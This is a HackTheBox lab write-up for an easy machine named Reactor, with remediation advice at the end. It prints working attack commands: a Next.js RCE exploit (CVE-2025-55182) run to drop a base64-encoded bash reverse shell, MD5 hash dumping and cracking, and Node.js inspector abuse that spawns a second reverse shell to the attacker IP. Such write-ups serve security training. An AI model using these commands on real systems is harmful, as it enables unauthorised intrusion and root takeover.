# Reactor — HackTheBox Writeup

**Platform:** HackTheBox | **Difficulty:** Easy | **Target IP:** 10.129.143.113 | **Attacker IP:** 10.10.15.130

## Machine info

![Machine info](images/01-machine-card.png)

## Summary

**Reactor** is a HackTheBox machine built around an unauthenticated remote code execution vulnerability in a Next.js monitoring dashboard application. The vulnerability allows arbitrary command execution without authentication, leading to a reverse shell and the recovery of credentials from a local SQLite database. A Node.js inspector left exposed on a root-owned process allows direct privilege escalation to root.

**Attack chain:** RCE in Next.js → Reverse shell as node → SQLite credentials → engineer access → Node.js Inspector exploit → Root

## 1. Reconnaissance

Reconnaissance began with a TCP port scan.

```
nmap -sS -sV -sC -oN scan.txt 10.129.143.113

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.16 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 ce:fd:0d:82:c0:23:ed:6e:4b:ea:13:fa:4f:ea:ef:b7 (ECDSA)
|_  256 f8:44:c6:46:58:7a:39:21:ef:16:44:e9:58:c2:f3:62 (ED25519)
3000/tcp open  ppp?
| fingerprint-strings: 
|   GetRequest: 
|     HTTP/1.1 200 OK
|     Vary: RSC, Next-Router-State-Tree, Next-Router-Prefetch, Next-Router-Segment-Prefetch, Accept-Encoding
|     x-nextjs-cache: HIT
|     x-nextjs-prerender: 1
|     x-nextjs-stale-time: 4294967294
|     X-Powered-By: Next.js
|     Cache-Control: s-maxage=31536000, 
|     ETag: "p02u6gnhufd8t"
|     Content-Type: text/html; charset=utf-8
|     Content-Length: 17175
|     Date: Sun, 06 Dec 2026 15:02:01 GMT
|     Connection: close
|     <!DOCTYPE html><html lang="en"><head>...<script s
|   HTTPOptions: 
|     HTTP/1.1 400 Bad Request
|     vary: RSC, Next-Router-State-Tree, Next-Router-Prefetch, Next-Router-Segment-Prefetch
|     Allow: GET
|     Allow: HEAD
|     Cache-Control: private, no-cache, no-store, max-age=0, must-revalidate
|     Date: Sun, 06 Dec 2026 15:02:01 GMT
|     Connection: close
|   Help, NCP, RPCCheck: 
|     HTTP/1.1 400 Bad Request
|     Connection: close
|   RTSPRequest: 
|     HTTP/1.1 400 Bad Request
|     vary: RSC, Next-Router-State-Tree, Next-Router-Prefetch, Next-Router-Segment-Prefetch
|     Allow: GET
|     Allow: HEAD
|     Cache-Control: private, no-cache, no-store, max-age=0, must-revalidate
|     Date: Sun, 06 Dec 2026 15:02:02 GMT
|_    Connection: close
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Two ports were open: SSH running `OpenSSH` 9.6p1 and an HTTP service on port 3000 that `nmap` could not identify by name, fingerprinted by its headers as a `Next.js` application.

## 2. Next.js Version Fingerprinting — Identifying CVE-2025-55182

The web application on port 3000 is a `Next.js` monitoring dashboard titled `ReactorWatch`.

![Dashboard](images/02-dashboard.png)

A `nuclei` scan fingerprinted the service and flagged a critical vulnerability:

```
nuclei -u http://10.129.143.113:3000/

[CVE-2025-55182] [http] [critical] http://10.129.143.113:3000/
[tech-detect:next.js] [http] [info] http://10.129.143.113:3000/
```

Extracting and beautifying the application's JavaScript chunks confirmed the exact backend versions: `Next.js` 15.0.3 and `React` 19.0.0-rc-66855b96-20241106, built with the `App Router`, both affected by CVE-2025-55182, an unauthenticated remote code execution vulnerability in `React Server Components`.

## 3. Reverse Shell as node

A public proof-of-concept for CVE-2025-55182, hosted at github.com/Chocapikk/CVE-2025-55182, confirmed command execution:

```
python3 exploit.py -u http://10.129.143.113:3000 -c "id"

Success
uid=999(node) gid=988(node) groups=988(node)
```

A manual reverse shell was built using a base64-encoded bash `/dev/tcp` payload written to `/tmp/revshell.sh`:

```
python3 exploit.py -u http://10.129.143.113:3000 -c "echo IyEvYmluL2Jhc2gKYmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNS4xMzAvNDQ0NCAwPiYx | base64 -d > /tmp/revshell.sh"
```

Execute permissions were granted:

```
python3 exploit.py -u http://10.129.143.113:3000 -c "chmod +x /tmp/revshell.sh"
```

With a listener running on port 4444, the script was executed to trigger the callback:

```
python3 exploit.py -u http://10.129.143.113:3000 -c "/tmp/revshell.sh"
```

![Initial shell as node](images/03-user-shell.png)

The shell was stabilized with the standard TTY upgrade sequence:

```
script /dev/null -c bash
Ctrl+Z
stty raw -echo; fg
export TERM=xterm
export SHELL=bash
```

## 4. SQLite Credentials — Pivot to engineer

Enumerating `/opt/reactor-app` revealed a `SQLite` database, `reactor.db`. Listing its tables:

```
sqlite3 reactor.db ".tables"

sensor_logs  users
```

Dumping the `users` table:

```
sqlite3 reactor.db "SELECT * FROM users;"

1|admin|a203b22191d744a4e70ada5c101b17b8|administrator|admin@reactor.htb
2|engineer|39d97110eafe2a9a68639812cd271e8e|operator|engineer@reactor.htb
```

Both hashes are MD5. The `engineer` hash cracked successfully; the `admin` hash remained unresolved:

![Engineer hash cracked](images/04-hash-cracked.png)

![Admin hash not found](images/05-hash-notfound.png)

The recovered password was used to pivot to `engineer`:

```
su engineer
```

![User target file](images/06-user-flag.png)

## 5. Privilege Escalation to Root

`sudo -l` showed `engineer` had no sudo rights, which led nowhere. Checking running processes instead revealed a root-owned `Node.js` process with its inspector/debugger exposed on localhost:

```
ps aux | grep node

root        1411  0.0  1.1 1065936 45360 ?       Ssl  15:00   0:00 /usr/bin/node --inspect=127.0.0.1:9229 /opt/uptime-monitor/worker.js
```

Querying the inspector's `/json` endpoint returned its WebSocket debugger URL:

```
curl http://127.0.0.1:9229/json

[ {
  "description": "node.js instance",
  "devtoolsFrontendUrl": "devtools://devtools/bundled/js_app.html?experiments=true&v8only=true&ws=127.0.0.1:9229/751d66dd-b8a6-4e3e-be06-3a17e312bf70",
  "devtoolsFrontendUrlCompat": "devtools://devtools/bundled/inspector.html?experiments=true&v8only=true&ws=127.0.0.1:9229/751d66dd-b8a6-4e3e-be06-3a17e312bf70",
  "faviconUrl": "https://nodejs.org/static/images/favicons/favicon.ico",
  "id": "751d66dd-b8a6-4e3e-be06-3a17e312bf70",
  "title": "/opt/uptime-monitor/worker.js",
  "type": "node",
  "url": "file:///opt/uptime-monitor/worker.js",
  "webSocketDebuggerUrl": "ws://127.0.0.1:9229/751d66dd-b8a6-4e3e-be06-3a17e312bf70"
} ]
```

The inspector was bound to localhost, so the port was forwarded over SSH using `engineer`'s credentials:

![SSH port forward](images/07-ssh-portforward.png)

Browsing directly to the forwarded port confirmed it only accepted WebSocket connections:

![WebSocket-only endpoint](images/08-websocket-error.png)

The `/json` endpoint, unlike the debugger path itself, still responded over plain HTTP through the tunnel, confirming the same debugger information was reachable:

![Inspector JSON via tunnel](images/09-inspector-json.png)

`websocat` connected to the WebSocket debugger and issued a `Runtime.evaluate` call, accessing `Node`'s module system through `process.mainModule.require`, since plain `require` is not exposed in the inspector's global scope:

```
websocat ws://127.0.0.1:9229/751d66dd-b8a6-4e3e-be06-3a17e312bf70
{"id":1,"method":"Runtime.evaluate","params":{"expression":"process.mainModule.require('child_process').execSync('bash -c \"bash -i >& /dev/tcp/10.10.15.130/5555 0>&1\"')"}}
```

![Root shell](images/10-root-shell.png)

![Root target file](images/11-root-flag.png)

## Root Cause & Remediation

| Issue | Fix |
|---|---|
| The exposed `Next.js` application was running an outdated version, 15.0.3, vulnerable to CVE-2025-55182, an unauthenticated remote code execution vulnerability in `React Server Components`. | Upgrade to a patched `Next.js` release, e.g. 15.0.5 for the 15.0.x line. Track security advisories and keep dependencies current going forward. |
| `reactor.db` stored user password hashes using unsalted MD5. The cracked password for `engineer` was also valid for the OS account. | Use a salted hashing algorithm such as `bcrypt` or `argon2` and avoid reusing credentials across the application and the OS. |
| A `Node.js` process running as root was left with its inspector exposed via `--inspect`, letting any user able to reach the port execute arbitrary code. | Never enable `--inspect` in production; if debugging is required, bind it only to a trusted interface and run it as a non-privileged user. |
